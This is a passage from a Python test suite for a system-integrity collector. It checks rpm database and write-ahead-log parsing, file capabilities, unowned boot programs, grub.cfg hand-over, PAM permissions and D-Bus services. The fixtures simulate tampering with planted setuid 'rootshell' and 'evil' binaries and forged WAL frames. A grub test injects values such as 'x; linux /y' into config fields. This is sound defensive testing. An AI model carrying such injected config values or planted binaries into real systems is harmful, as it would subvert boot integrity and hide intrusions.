                ("/usr/bin/su", b"\x7fELF su", 0o100755, 0, "", 0, "daemon"),  # owner changed
                ("/usr/share/man/man1/ps.1.gz", b"original man", 0o100644, 0, ""),  # data
                ("/usr/sbin/sshd", good, 0o100755, 0, "", 0, "root", ""),
            ][:-1]
            + [
                ("/usr/bin/ping", b"\x7fELF ping", 0o100755, 0, "", 0, "root", "cap_net_raw=ep"),
            ]
        )
        self.write("usr/bin/ping", b"\x7fELF ping")
        Path(self.root, "usr/bin/ping").chmod(0o755)
        self.write("usr/share/man/man1/ps.1.gz", b"different man page")
        self.write("usr/bin/su", b"\x7fELF su")
        Path(self.root, "usr/bin/su").chmod(0o755)
        # The files here belong to whoever runs the tests: call that root.
        self.write(
            "etc/passwd",
            f"root:x:{os.getuid()}:{os.getgid()}::/root:/bin/bash\ndaemon:x:1:1::/:/sbin/nologin\n".encode(),
        )
        self.write("etc/group", f"root:x:{os.getgid()}:\n".encode())
        Path(self.root, "var/lib/rpm").mkdir(parents=True)
        database = Path(self.root, "var/lib/rpm/rpmdb.sqlite")
        connection = sqlite3.connect(database)
        connection.execute("PRAGMA journal_mode=WAL")  # as RHEL's rpm uses it
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        connection.execute("INSERT INTO Packages (blob) VALUES (?)", (rpm_package("base", files),))
        connection.execute("INSERT INTO Packages (blob) VALUES (?)", (b"\0\0\0\5garbage",))
        connection.execute(
            "INSERT INTO Packages (blob) VALUES (?)", (rpm_header([(1000, 6, "gpg-pubkey")]),)
        )
        connection.commit()
        connection.close()
        if wal:
            self.write("var/lib/rpm/rpmdb.sqlite-wal", wal)
        return database

    def test_rpm_checks_from_its_database(self):
        database = self.rpm_fixture()
        before = sorted(os.listdir(database.parent))
        records = collect(self.root, ["package_verify"])
        self.assertEqual(sorted(os.listdir(database.parent)), before)  # no -shm or -wal made
        changed = {(r["path"], r["result"]) for r in records_named(records, "package_file_changed")}
        self.assertEqual(
            changed,
            {
                ("/usr/bin/ps", "changed"),
                ("/usr/bin/gone", "missing"),
                ("/usr/bin/passwd", "mode"),
                ("/usr/bin/vi", "link"),
                ("/usr/bin/su", "owner"),
                ("/usr/bin/ping", "capabilities"),
            },
        )
        owner = [
            r for r in records_named(records, "package_file_changed") if r["result"] == "owner"
        ][0]
        self.assertEqual((owner["expected_owner"], owner["owner"]), ("daemon", "root"))
        mode = [r for r in records_named(records, "package_file_changed") if r["result"] == "mode"][
            0
        ]
        self.assertEqual((mode["expected_mode"], mode["mode"]), ("100755", "104755"))
        conf = records_named(records, "conffile_changed")
        self.assertEqual(
            [(c["path"], c["result"]) for c in conf], [("/etc/ssh/sshd_config", "changed")]
        )
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(
            (summary["manager"], summary["packages"], summary["malformed_headers"]), ("rpm", 1, 1)
        )
        self.assertEqual(summary["critical_checked"], summary["critical_files"])
        self.assertFalse(summary["wal_pending"])
        self.assertFalse(summary["complete"])  # one malformed header: a gap
        self.assertEqual(summary["files_result"]["not_hashed"], 1)  # the man page
        self.assertEqual(sources(records), {})
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "ok")

    def test_a_changed_folder_s_package_sends_what_its_services_say_of_their_folders(self):
        import sqlite3

        units = {
            "fwupd": b"[Unit]\nStateDirectory=no\n[Service]\n# StateDirectory=x\n"
            b"ExecStart=/x --key=1\n"
            b"StateDirectory = fwupd\nStateDirectoryMode=0755\n[Install]\nCacheDirectory=no\n",
            "edited": b"[Service]\nStateDirectory=fwupd\n",
            "continued": b"[Service]\nStateDirectory=a \\\n b\n",
            "silent": b"[Service]\nExecStart=/x\n",
        }
        files = [("/var/lib/fwupd", None, 0o040700, 0, "")]
        for name, text in units.items():
            where = f"/usr/lib/systemd/system/{name}.service"
            self.write(where[1:], text + (b"#\n" if name == "edited" else b""))
            Path(self.root, where[1:]).chmod(0o644)
            files.append((where, text, 0o100644, 0, ""))
        Path(self.root, "var/lib/fwupd").mkdir(parents=True)
        Path(self.root, "var/lib/fwupd").chmod(0o755)
        self.write("usr/lib/systemd/system/quiet.service", units["fwupd"])
        Path(self.root, "usr/lib/systemd/system/quiet.service").chmod(0o644)
        quiet = [("/usr/lib/systemd/system/quiet.service", units["fwupd"], 0o100644, 0, "")]
        Path(self.root, "var/lib/rpm").mkdir(parents=True)
        connection = sqlite3.connect(Path(self.root, "var/lib/rpm/rpmdb.sqlite"))
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        for package, listed in (("fwupd", files), ("quiet", quiet)):
            connection.execute(
                "INSERT INTO Packages (blob) VALUES (?)", (rpm_package(package, listed),)
            )
        connection.commit()
        connection.close()
        records = collect(self.root, ["package_verify"])
        self.assertEqual(
            [
                {k: r[k] for k in ("path", "package", "lines")}
                for r in records_named(records, "package_service")
            ],
            [
                {
                    "path": "/usr/lib/systemd/system/fwupd.service",
                    "package": "fwupd",
                    "lines": ["StateDirectory=fwupd", "StateDirectoryMode=0755"],
                }
            ],
        )

    def test_what_a_unit_says_of_its_folders(self):
        lines = load_collector(self.root).service_folder_lines
        folder = b"StateDirectory=x"
        self.assertEqual(
            lines(b"[Service]\r\nDynamicUser=yes\r\n" + folder + b"\r\nLogsDirectoryMode=0700\n"),
            ["DynamicUser=yes", "StateDirectory=x", "LogsDirectoryMode=0700"],
        )
        self.assertEqual(lines(b"[Service]\nExecStart=/x \\\n  -y\n\n" + folder), [folder.decode()])
        for unclear in (
            b"[Service]\nEnvironment=A \\\n" + folder,  # part of Environment=
            b"[Service]\nEnvironment=A \\\n# a comment inside\n" + folder,
            b"[Service]\n" + folder + b" \\\n y",
            b"[Service]\nEnvironment=A \\\n[Install]\n" + folder,
            b"[Service]\n" + folder + b"x" * 600,
        ):
            self.assertIsNone(lines(unclear), unclear)
        # Only a newline ends a line for systemd.
        self.assertEqual(lines(b"[Service]\nExecStart=/x\x0c" + folder), [])
        self.assertEqual(lines("[Service]\nExecStart=/x\u2028".encode() + folder), [])

    def test_only_a_unit_that_is_surely_its_package_s_is_sent(self):
        collector = load_collector(self.root)
        text = b"[Service]\nStateDirectory=x\n"

        def sent(
            name="a.service", algorithm="sha256", flags=0, mode=0o100644, limit=200, late=False
        ):
            where = "/usr/lib/systemd/system/" + name
            self.write(where[1:], text)
            digest = hashlib.new(algorithm, text).hexdigest()
            entry = ("p", where, digest, algorithm, mode, flags, 0, "", "root", "root", "")
            records = []
            run = types.SimpleNamespace(
                out_of_time=lambda: late,
                refusal=lambda *_a, **_k: None,
                stream=types.SimpleNamespace(record=lambda *r: records.append(r)),
            )
            collector.MAX_SERVICES = limit
            collector.record_package_services(run, "package_verify", [entry, entry], {"p"})
            return len(records)

        self.assertEqual(sent(), 2)
        self.assertEqual(sent(algorithm="sha512"), 2)
        for other in (
            {"algorithm": "md5"}, {"algorithm": "sha1"}, {"name": "sub/a.service"},
            {"name": "a.socket"}, {"flags": collector.RPMFILE_GHOST},
            {"flags": collector.RPMFILE_CONFIG}, {"mode": 0o120777}, {"late": True}, {"limit": 0},
        ):  # fmt: skip
            self.assertEqual(sent(**other), 0, other)
        self.assertEqual(sent(limit=1), 1)

    def rpm_in_the_log(self):
        """rpm's database as AlmaLinux 10's cloud image has it: `base` in the file, and in the
        write-ahead log only, `late` installed and `base` updated so it has /usr/sbin/new too.
        The writer stays open: closing it would move the log into the file."""
        import sqlite3

        def package(name, *paths):
            files = [(p, b"\x7fELF" + p.encode(), 0o100755, 0, "") for p in paths]
            for p, content, _, _, _ in files:
                self.write(p[1:], content)
                Path(self.root, p[1:]).chmod(0o755)
            return rpm_package(name, files)

        self.write("etc/passwd", f"root:x:{os.getuid()}:{os.getgid()}::/root:/bin/bash\n".encode())
        self.write("etc/group", f"root:x:{os.getgid()}:\n".encode())
        database = Path(self.root, "usr/lib/sysimage/rpm/rpmdb.sqlite")
        database.parent.mkdir(parents=True)
        writer = sqlite3.connect(database)
        self.addCleanup(writer.close)
        writer.execute("PRAGMA journal_mode=WAL")
        writer.execute("PRAGMA wal_autocheckpoint=0")
        writer.execute(
            "CREATE TABLE IF NOT EXISTS 'Packages'"
            " (hnum INTEGER PRIMARY KEY AUTOINCREMENT, blob BLOB NOT NULL)"
        )
        insert = "INSERT INTO Packages (blob) VALUES (?)"
        writer.execute(insert, (package("base", "/usr/bin/old"),))
        writer.commit()
        writer.execute("PRAGMA wal_checkpoint(TRUNCATE)")
        many = [f"/usr/bin/late{i}" for i in range(200)]  # a header over several pages
        writer.execute(insert, (package("late", *many),))
        writer.commit()
        writer.execute("DELETE FROM Packages WHERE hnum = 1")
        writer.execute(insert, (package("base", "/usr/bin/old", "/usr/sbin/new"),))
        writer.commit()
        return database

    def seen_of_rpm(self, database):
        """(packages listed, programs that belong to none, files of the packages verified,
        whether the software and package_verify modules say the log wasn't read)."""
        before = {p.name: p.stat().st_mtime_ns for p in database.parent.iterdir()}
        records = collect(self.root, ["software", "system_files", "package_verify"])
        after = {p.name: p.stat().st_mtime_ns for p in database.parent.iterdir()}
        self.assertEqual(after, before)  # nothing written
        [summary] = records_named(records, "package_verify_summary")
        return (
            sorted(r["name"] for r in records_named(records, "package")),
            sorted(r["path"] for r in records_named(records, "unowned_executable")),
            summary["files"],
            (bool(records_named(records, "packages_pending")), summary["wal_pending"]),
        )

    def test_packages_still_in_rpms_write_ahead_log_are_read(self):
        """AlmaLinux 10's cloud image has its last installs only there: 33 of its own programs
        looked as if they belonged to no package."""
        database = self.rpm_in_the_log()
        self.write("usr/bin/planted", b"\x7fELF planted")
        Path(self.root, "usr/bin/planted").chmod(0o755)
        self.assertEqual(
            self.seen_of_rpm(database),
            (["base", "late"], ["/usr/bin/planted"], 202, (False, False)),
        )

    def test_a_write_ahead_log_that_cant_be_read_leaves_the_file_and_says_so(self):
        database = self.rpm_in_the_log()
        log = Path(str(database) + "-wal")
        whole = log.read_bytes()
        damaged = bytearray(whole)
        damaged[40] ^= 1  # the first frame's checksum no longer holds, and commits follow
        other = Path(self.root, "other")
        other.write_bytes(whole)
        for case in ("no log at all", "damaged", "link"):
            log.unlink()
            if case == "link":
                log.symlink_to(other)
            else:
                log.write_bytes(damaged if case == "damaged" else b"x" * 100)
            with self.subTest(case):
                packages, unowned, files, said = self.seen_of_rpm(database)
                self.assertEqual((packages, files, said), (["base"], 1, (True, True)))
                self.assertEqual(len(unowned), 201)

    def rpm_seen_both_ways(self, database):
        """What rpm_headers gives (headers, pending), and what SQLite itself reads from a copy
        (it tidies the log away when done), or None if it refuses."""
        code = (
            "import sqlite3,sys,hashlib\nc=sqlite3.connect(sys.argv[1])\n"
            "for (b,) in c.execute('SELECT blob FROM Packages'):\n"
            "    print(hashlib.sha256(b).hexdigest())"
        )
        collector = load_collector(self.root)
        run, _ = direct_run(collector)
        where = "/" + str(database.relative_to(self.root))
        try:
            with collector.rpm_headers(run, where) as (headers, pending):
                ours = [hashlib.sha256(h).hexdigest() for h in headers]
        except Exception as exc:  # noqa: BLE001 - as SQLite's own refusal of the file
            ours, pending = type(exc).__name__, True
        copy = Path(tempfile.mkdtemp(dir=self.root), "copy")
        for end in ("", "-wal"):
            shutil.copy(str(database) + end, str(copy) + end)
        found = subprocess.run(  # noqa: S603
            [sys.executable, "-c", code, str(copy)], capture_output=True, text=True, timeout=20
        )
        return ours, bool(pending), found.stdout.split() if not found.returncode else None

    def test_a_log_sqlite_reads_otherwise_is_never_believed(self):
        """An intruder's log must not show this check packages that rpm doesn't see."""
        import sqlite3

        def frames(page_size, salts, running, pages, collector):
            out = b""
            for number, commit, page in pages:
                head = struct.pack(">2I", number, commit)
                running = collector._wal_sum(
                    page, False, *collector._wal_sum(head, False, *running)
                )
                out += head + salts + struct.pack(">2I", *running) + page
            return out

        collector = load_collector(self.root)
        cases = {}
        # The database is open in another program, whose index doesn't count the last frame.
        database = self.rpm_in_the_log()
        log = Path(str(database) + "-wal")
        whole = log.read_bytes()
        ours, pending, theirs = self.rpm_seen_both_ways(database)
        self.assertEqual((ours, pending), (theirs, False))  # as it is
        size = struct.unpack(">I", whole[8:12])[0]
        last = whole[-(24 + size) :]
        planted = bytearray(last[24:])
        cases["a frame the index doesn't count"] = whole + frames(
            size,
            whole[16:24],
            struct.unpack(">2I", last[16:24]),
            [(struct.unpack(">I", last[:4])[0], struct.unpack(">I", last[4:8])[0], bytes(planted))],
            collector,
        )
        head = struct.pack(">6I", 0x377F0682, 3007000, 1024, 0, 1, 2)
        running = collector._wal_sum(head, False, 0, 0)
        cases["another page size"] = (
            head
            + struct.pack(">2I", *running)
            + frames(1024, head[16:24], running, [(1, 40, bytes(1024))], collector)
        )
        for case, content in cases.items():
            with self.subTest(case):
                log.write_bytes(content)
                _, pending, _ = self.rpm_seen_both_ways(database)
                self.assertTrue(pending)
        # Another table than rpm's: names in it could be told apart otherwise than by SQLite.
        for number, columns in enumerate(
            ("x BLOB DEFAULT 'a, blob q', blob BLOB, y BLOB", "hnum INTEGER PRIMARY KEY, y, blob")
        ):
            other = Path(self.root, f"other{number}.sqlite")
            writer = sqlite3.connect(other)
            self.addCleanup(writer.close)
            writer.execute("PRAGMA journal_mode=WAL")
            writer.execute(f"CREATE TABLE Packages ({columns})")
            writer.execute("INSERT INTO Packages (blob, y) VALUES (x'01', x'02')")
            writer.commit()
            with self.subTest(columns):
                self.assertTrue(self.rpm_seen_both_ways(other)[1])

    def test_a_database_whose_pages_lead_round_costs_little(self):
        """Each page of a tree can name thousands of others: refused once there are more than
        the database has."""
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        size, count = 4096, 50
        page = bytearray(size)
        page[0] = 5
        page[3:5] = struct.pack(">H", 2000)
        page[8:12] = struct.pack(">I", 3)
        data = bytearray(bytes(page) * count)
        data[:100] = bytes(100)
        data[:16] = b"SQLite format 3\0"
        data[16:24] = bytes([16, 0, 2, 2, 0, 64, 32, 32])
        data[44:48] = data[56:60] = struct.pack(">I", 1)
        data[47] = 4
        with self.assertRaisesRegex(ValueError, "more pages"):
            list(collector._SqliteImage(run, data).rows(2))
        for at, value in ((18, 3), (21, 65), (31, 51), (47, 9)):  # what SQLite refuses to open
            odd = bytearray(data)
            odd[at] = value
            with self.assertRaises(ValueError):
                collector._SqliteImage(run, odd)

    def test_rpms_write_ahead_log_cant_use_up_the_modules_time(self):
        from unittest import mock

        database = self.rpm_in_the_log()
        collector = load_collector(self.root)
        run, _ = direct_run(collector)
        deadline = run.deadline

        def endless(run, *_):
            self.assertLess(run.deadline, deadline)
            raise collector.ModuleTimeout

        where = "/" + str(database.relative_to(self.root))
        with (
            mock.patch.object(collector, "apply_wal", endless),
            collector.rpm_headers(run, where) as (headers, pending),
        ):
            self.assertEqual((len(list(headers)), pending > 0), (1, True))
        self.assertEqual(run.deadline, deadline)

    def test_a_header_with_values_of_another_type_is_one_malformed_header(self):
        """A package name that is a list, or flags that are text, ended the whole module."""
        from unittest import mock

        collector = load_collector(self.root)
        folder = [("/var/lib/x", None, 0o040700, 0, "")]
        real = collector.RpmHeader.get
        run = types.SimpleNamespace(check_time=lambda: None)
        rows = [rpm_package("p", folder)]
        self.assertEqual(collector._rpm_entries(run, rows)[1:3], (1, 0))
        for tag, value in ((collector.RPMTAG_NAME, ["p"]), (collector.RPMTAG_FILEFLAGS, ["1"])):
            wrong = lambda self, t, tag=tag, value=value: value if t == tag else real(self, t)  # noqa: E731
            with mock.patch.object(collector.RpmHeader, "get", wrong):
                entries, _, malformed, _ = collector._rpm_entries(run, rows)
            self.assertEqual((entries, malformed), ([], 1))

    def test_entry_cap_is_reported(self):
        self.rpm_fixture()
        collector = load_collector(self.root)
        collector.MAX_PACKAGE_FILES = 0
        out = io.BytesIO()
        collector.main(settings(["package_verify"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        summary = records_named(records, "package_verify_summary")[0]
        self.assertTrue(summary["listing_truncated"])
        self.assertFalse(summary["complete"])

    def test_pending_write_ahead_log_is_reported(self):
        self.rpm_fixture(wal=b"not empty")
        records = collect(self.root, ["package_verify"])
        self.assertTrue(records_named(records, "package_verify_summary")[0]["wal_pending"])

    def test_hostile_header_offsets_are_contained(self):
        collector = load_collector(self.root)
        blob = struct.pack(">II", 1, 4) + struct.pack(">iiii", 1117, 8, 2, 1000) + b"ab\0\0"
        header = collector.RpmHeader(blob)
        with self.assertRaises(ValueError):
            header.get(1117)
        with self.assertRaises(ValueError):
            collector.RpmHeader(struct.pack(">II", 5, 99))


def vfs_cap(permitted, inheritable=0, effective=True, revision=2, root=None):
    """A security.capability value, built independently of the collector."""
    magic = {1: 0x01000000, 2: 0x02000000, 3: 0x03000000}[revision] | (1 if effective else 0)
    data = magic.to_bytes(4, "little")
    for half in range(1 if revision == 1 else 2):
        data += ((permitted >> (32 * half)) & 0xFFFFFFFF).to_bytes(4, "little")
        data += ((inheritable >> (32 * half)) & 0xFFFFFFFF).to_bytes(4, "little")
    if revision == 3:
        data += (root or 0).to_bytes(4, "little")
    return data


class CapabilityTests(unittest.TestCase):
    def setUp(self):
        self.collector = load_collector("/nonexistent")

    def test_decode_each_revision(self):
        decode = self.collector.decode_capabilities
        self.assertEqual(decode(vfs_cap(1 << 13)), ({"cap_net_raw": "ep"}, None))
        self.assertEqual(
            decode(vfs_cap(1 << 7, revision=1, effective=False)), ({"cap_setuid": "p"}, None)
        )
        caps, root = decode(vfs_cap(1 << 21, inheritable=1 << 21, revision=3, root=100000))
        self.assertEqual((caps, root), ({"cap_sys_admin": "eip"}, 100000))
        self.assertEqual(decode(vfs_cap(1 << 40))[0], {"cap_checkpoint_restore": "ep"})
        self.assertEqual(decode(vfs_cap(1 << 50))[0], {"cap_50": "ep"})

    def test_malformed_values_are_rejected(self):
        for raw in (b"", b"\0\0\0\x09" + b"\0" * 16, vfs_cap(1)[:-1], vfs_cap(1) + b"x"):
            with self.assertRaises(ValueError, msg=raw):
                self.collector.decode_capabilities(raw)

    def test_attribute_read_errors_are_not_no_capabilities(self):
        from unittest import mock

        with mock.patch("os.getxattr", side_effect=OSError(errno.EIO, "I/O error")):
            with self.assertRaises(ValueError):
                self.collector.file_capabilities("/usr/bin/x")
        with mock.patch("os.getxattr", side_effect=OSError(errno.ENODATA, "No data")):
            self.assertEqual(self.collector.file_capabilities("/usr/bin/x"), ({}, None))

    def test_libcap_numbers_for_unnamed_capabilities(self):
        parse = self.collector.parse_capabilities_text
        self.assertEqual(parse("41=ep"), {"cap_41": "ep"})
        self.assertEqual(parse("13=ep"), {"cap_net_raw": "ep"})

    def test_text_round_trip(self):
        text = self.collector.capabilities_text(
            {"cap_net_raw": "ep", "cap_net_admin": "ep", "cap_sys_time": "p"}
        )
        self.assertEqual(text, "cap_net_admin,cap_net_raw=ep cap_sys_time=p")
        parse = self.collector.parse_capabilities_text
        self.assertEqual(
            parse(text), {"cap_net_admin": "ep", "cap_net_raw": "ep", "cap_sys_time": "p"}
        )
        self.assertEqual(parse("cap_net_raw+ep"), {"cap_net_raw": "ep"})
        self.assertEqual(parse("cap_net_raw=ep cap_net_raw-e"), {"cap_net_raw": "p"})
        self.assertEqual(parse(""), {})
        self.assertEqual(len(parse("=ep")), len(self.collector.CAP_NAMES))
        with self.assertRaises(ValueError):
            parse("cap net raw")


class SystemFilesTests(FixtureRoot):
    def fixture(self):
        self.write("var/lib/dpkg/status", b"Package: coreutils\n")
        self.write(
            "var/lib/dpkg/info/coreutils.list",
            b"/.\n/bin\n/bin/ls\n/usr/bin/passwd\n/usr/bin/ping\n",
        )
        os.symlink("usr/bin", Path(self.root, "bin"))
        for name, mode in (
            ("usr/bin/ls", 0o755),
            ("usr/bin/passwd", 0o4755),
            ("usr/bin/ping", 0o755),
            ("usr/bin/evil", 0o755),
            ("usr/bin/rootshell", 0o4755),
            ("usr/lib/x86_64-linux-gnu/libhide.so", 0o755),
            ("usr/local/bin/tool", 0o755),
            ("usr/share/doc/x/README", 0o644),
            ("opt/app/run", 0o755),
            ("etc/cron.daily/job", 0o755),
        ):
            self.write(name, b"\x7fELF " + name.encode()).chmod(mode)

    def start_programs(self, **attributes):
        records = self.run_with(**attributes)
        [summary] = records_named(records, "start_programs_summary")
        [done] = records_named(records, "start_programs_done")
        summary = {**summary, "complete": done["complete"]}
        self.assertEqual(summary.pop("mounted"), [])  # a fixture mounts nothing
        return {r["path"]: r for r in records_named(records, "start_program")}, summary

    def test_start_up_programs_that_no_package_owns(self):
        self.fixture()
        self.write("var/lib/dpkg/status", b"Package: coreutils\n\nPackage: shim-signed\n")
        listed = b"/usr/lib/shim/shimx64.efi.signed.latest\n/boot/efi/EFI/own/own.efi\n"
        self.write("var/lib/dpkg/info/shim-signed.list", listed)
        self.write("usr/lib/shim/shimx64.efi.signed.latest", b"MZ shim")
        for name, data in (
            ("ubuntu/shimx64.efi", b"MZ shim"),
            ("ubuntu/grubx64.efi", b"MZ evil"),
            ("ubuntu/BOOTX64.CSV", b"shimx64.efi,ubuntu"),
            ("ubuntu/grub.cfg", b"search.fs_uuid 1"),
            ("ubuntu/odd.dat", b"MZ by another name"),
            ("own/own.efi", b"MZ owned"),
        ):
            self.write("boot/efi/EFI/" + name, data)
        found, summary = self.start_programs()
        self.assertEqual(
            {
                p.replace("/boot/efi/EFI/ubuntu/", ""): (r["settings"], r.get("packaged"))
                for p, r in found.items()
            },
            {
                "shimx64.efi": (False, True),
                "grubx64.efi": (False, False),
                "grub.cfg": (True, None),
                "odd.dat": (False, False),
            },
        )  # fmt: skip
        self.assertEqual(found["/boot/efi/EFI/ubuntu/grubx64.efi"]["sha256"],
                         hashlib.sha256(b"MZ evil").hexdigest())  # fmt: skip
        self.assertEqual(summary, {"looked": ["/boot/efi"], "complete": True, "compared": True})
        _, summary = self.start_programs(MAX_START_PROGRAMS=2)
        self.assertFalse(summary["complete"])
        # The same disk by another name is one, and one that isn't connected isn't looked at.
        os.symlink("boot/efi", Path(self.root, "efi"))
        self.assertEqual(self.start_programs()[1]["looked"], ["/boot/efi"])

    def test_a_start_up_program_anywhere_on_the_start_up_disk(self):
        self.fixture()
        self.write("efi/EFI/BOOT/BOOTX64.EFI", b"MZ 1")
        self.write("efi/hid.bin", b"MZ 2")
        self.write("efi/loader/grub.cfg", b"not where grub reads it")
        self.write("boot/vmlinuz", b"MZ no start-up disk of its own")
        self.write("usr/lib/modules/7.1/vmlinuz", b"MZ no start-up disk of its own")
        self.write("var/lib/dpkg/info/coreutils.list", b"/usr/lib/modules/7.1/vmlinuz\n")
        found, summary = self.start_programs()
        self.assertEqual(sorted(found), ["/efi/EFI/BOOT/BOOTX64.EFI", "/efi/hid.bin"])
        self.assertEqual(summary["looked"], ["/efi"])
        # /boot is the start-up disk itself on some: its kernels are start-up programs.
        os.makedirs(Path(self.root, "boot/EFI"))
        found, summary = self.start_programs()
        self.assertTrue(found["/boot/vmlinuz"]["packaged"])  # a copy of its package's
        self.assertEqual(summary["looked"], ["/efi", "/boot"])

    def test_what_of_the_start_up_disk_is_looked_at_and_said(self):
        self.fixture()
        listed = b"/boot/efi/EFI/rocky/grub.cfg\n/boot/efi/EFI/rocky/shim.efi\n"
        self.write("var/lib/dpkg/info/coreutils.list", listed)
        self.write("usr/lib/modules/7.1/vmlinuz", b"MZ kernel")
        self.write("boot/efi/EFI/rocky/grub.cfg", b"a package lists it, with no content")
        self.write("boot/efi/EFI/rocky/shim.efi", b"MZ its own")
        self.write("boot/efi/" + "d/" * 12 + "deep.efi", b"MZ deep")
        found, summary = self.start_programs()
        self.assertEqual([p.rpartition("/")[2] for p in sorted(found)], ["grub.cfg", "deep.efi"])
        self.assertTrue(summary["complete"])
        self.write("boot/efi/" + "d/" * 40 + "deeper.efi", b"MZ deeper")
        self.assertFalse(self.start_programs()[1]["complete"])
        # No more is hashed than the limit, in all.
        found, _ = self.start_programs(MAX_START_BYTES=40)
        self.assertEqual(sorted(r.get("hash_skipped") or "" for r in found.values()),
                         ["", "larger than the limit"])  # fmt: skip

    def test_an_rpm_system_s_kernels_are_compared_with_their_package_s_copy(self):
        self.write("boot/vmlinuz-1", b"MZ one")
        self.write("boot/vmlinuz-2", b"MZ evil")
        self.write("boot/vmlinuz-0-rescue-x", b"not looked at for its first bytes")
        self.write("boot/config-1", b"MZ")
        os.symlink("vmlinuz-1", Path(self.root, "boot/vmlinuz"))
        self.write("boot/evil", b"another")
        os.symlink("evil", Path(self.root, "boot/vmlinuz-3"))  # what it leads to is started
        for number in (1, 2):
            self.write(f"usr/lib/modules/{number}/vmlinuz", b"MZ one")
        self.write("boot/efi/EFI/BOOT/x.efi", b"MZ x")
        collector = load_collector(self.root)
        owners = {f"/usr/lib/modules/{n}/vmlinuz": "k" for n in (1, 2)} | {"/boot/vmlinuz-1": "k"}
        for manager, kernels in (("rpm", 5), ("dpkg", 0), ("pacman", 5)):
            run, read = direct_run(collector)
            collector.record_start_programs(run, "system_files", manager, owners, True, {})
            sent = read()
            found = {r["path"]: r.get("packaged") for r in records_named(sent, "start_program")}
            self.assertEqual(found.pop("/boot/efi/EFI/BOOT/x.efi"), False)
            self.assertEqual(len(found), kernels, manager)
            [summary] = records_named(sent, "start_programs_summary")
            looked = ["/boot/efi", "/boot"] if kernels else ["/boot/efi"]
            self.assertEqual(summary["looked"], looked)
            if kernels:
                self.assertEqual(
                    found,
                    {"/boot/vmlinuz-1": True, "/boot/vmlinuz-2": False,
                     "/boot/vmlinuz-0-rescue-x": False, "/boot/vmlinuz": True,
                     "/boot/vmlinuz-3": False},
                )  # fmt: skip

    def test_an_rpm_system_s_kernel_on_the_start_up_disk_itself(self):
        """Its package lists it, and has no content for it to compare."""
        os.makedirs(Path(self.root, "boot/EFI"))
        self.write("boot/vmlinuz-1", b"MZ evil")
        self.write("usr/lib/modules/1/vmlinuz", b"MZ one")
        collector = load_collector(self.root)
        owners = {"/boot/vmlinuz-1": "k", "/usr/lib/modules/1/vmlinuz": "k"}
        for manager, expected in (("rpm", [("/boot/vmlinuz-1", False)]), ("dpkg", [])):
            run, read = direct_run(collector)
            collector.record_start_programs(run, "system_files", manager, owners, True, {})
            sent = records_named(read(), "start_program")
            self.assertEqual([(r["path"], r["packaged"]) for r in sent], expected)

    def test_what_a_grub_cfg_that_hands_over_starts(self):
        starts = load_collector(self.root).grub_starts
        uuid = "702aba90-c69c-4fea-9f78-16b469555573"
        installed = (
            f"search --fs-uuid --set=root {uuid}\nset prefix=($root)/grub2\n"
            "configfile ($root)/grub2/grub.cfg\n"
        )
        rewritten = (
            f"search --no-floppy --root-dev-only --fs-uuid --set=dev {uuid}\n"
            "set prefix=($dev)/grub2\nexport $prefix\nconfigfile $prefix/grub.cfg\n"
        )
        for text in (installed, rewritten):
            self.assertEqual(starts(text), f"{uuid} /grub2/grub.cfg")
        for before, after in (
            ("/grub2/grub.cfg", "/evil/grub.cfg"),
            ("($root)/grub2/grub.cfg", "(hd1)/grub2/grub.cfg"),
            ("configfile", "linux /x\nconfigfile"),
            ("configfile", "source"),
            ("--set=root", "--set=dev"),
            ("--fs-uuid", "--label"),
            (uuid, "x; linux /y"),
            ("grub.cfg", "grub.cfg; linux /y"),
            ("($root)/grub2\n", "($root)/grub2/../evil\n"),
        ):
            self.assertIn(before, installed)
            self.assertIsNone(starts(installed.replace(before, after)), after)

    def test_who_can_change_pam_s_files_and_folders(self):
        self.write("etc/pam.d/su", b"auth required x.so\n")
        self.write("etc/security/login", b"auth required x.so\n")
        os.symlink("../security/login", Path(self.root, "etc/pam.d/login"))
        Path(self.root, "etc/pam.d").chmod(0o777)
        Path(self.root, "etc/security").chmod(0o755)
        collector = load_collector(self.root)
        collector.has_access_list = lambda absolute: absolute == "/etc/pam.d/su"
        run, read = direct_run(collector)
        collector.record_pam_access(run, "pam", ["/etc/pam.d/su", "/etc/pam.d/login"])
        sent = read()
        folders = {r["path"]: r["mode"] for r in records_named(sent, "pam_folder")}
        self.assertEqual(folders, {"/etc/pam.d": "0777", "/etc/security": "0755"})
        self.assertEqual(records_named(sent, "access_lists")[0]["paths"], ["/etc/pam.d/su"])

    def test_pam_s_own_folders_come_first_of_many(self):
        self.write("etc/pam.d/su", b"")
        names = ["/etc/pam.d/su"]
        for n in range(120):
            self.write(f"a{n:03}/x", b"")
            os.symlink(f"/a{n:03}/x", Path(self.root, f"etc/pam.d/l{n}"))
            names.append(f"/etc/pam.d/l{n}")
        run, read = direct_run(load_collector(self.root))
        load_collector(self.root).record_pam_access(run, "pam", names)
        sent = read()
        folders = [r["path"] for r in records_named(sent, "pam_folder")]
        self.assertEqual(folders[0], "/etc/pam.d")
        self.assertLessEqual(len(folders), 100)
        [cut] = records_named(sent, "not_examined")
        self.assertIn("more folders", cut["reason"])

    def test_which_d_bus_services_no_package_has(self):
        self.fixture()
        self.write("var/lib/dpkg/info/coreutils.list", b"/usr/share/dbus-1/services/a.service\n")
        for name in ("a", "b"):
            self.write(f"usr/share/dbus-1/services/{name}.service", b"[D-BUS Service]\nExec=/x\n")
        [found] = records_named(self.run_with(), "dbus_services")
        self.assertEqual(
            (found["unowned"], found["complete"]), (["/usr/share/dbus-1/services/b.service"], True)
        )

    def test_a_server_without_a_start_up_disk(self):
        self.fixture()
        self.assertEqual(
            self.start_programs(), ({}, {"looked": [], "complete": True, "compared": True})
        )

    def run_with(self, caps=None, **attributes):
        collector = load_collector(self.root)
        if caps is not None:
            collector.file_capabilities = lambda absolute: (caps.get(absolute, {}), None)
        for name, value in attributes.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(settings(["system_files"]), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def test_privileged_capable_and_unowned_files(self):
        self.fixture()
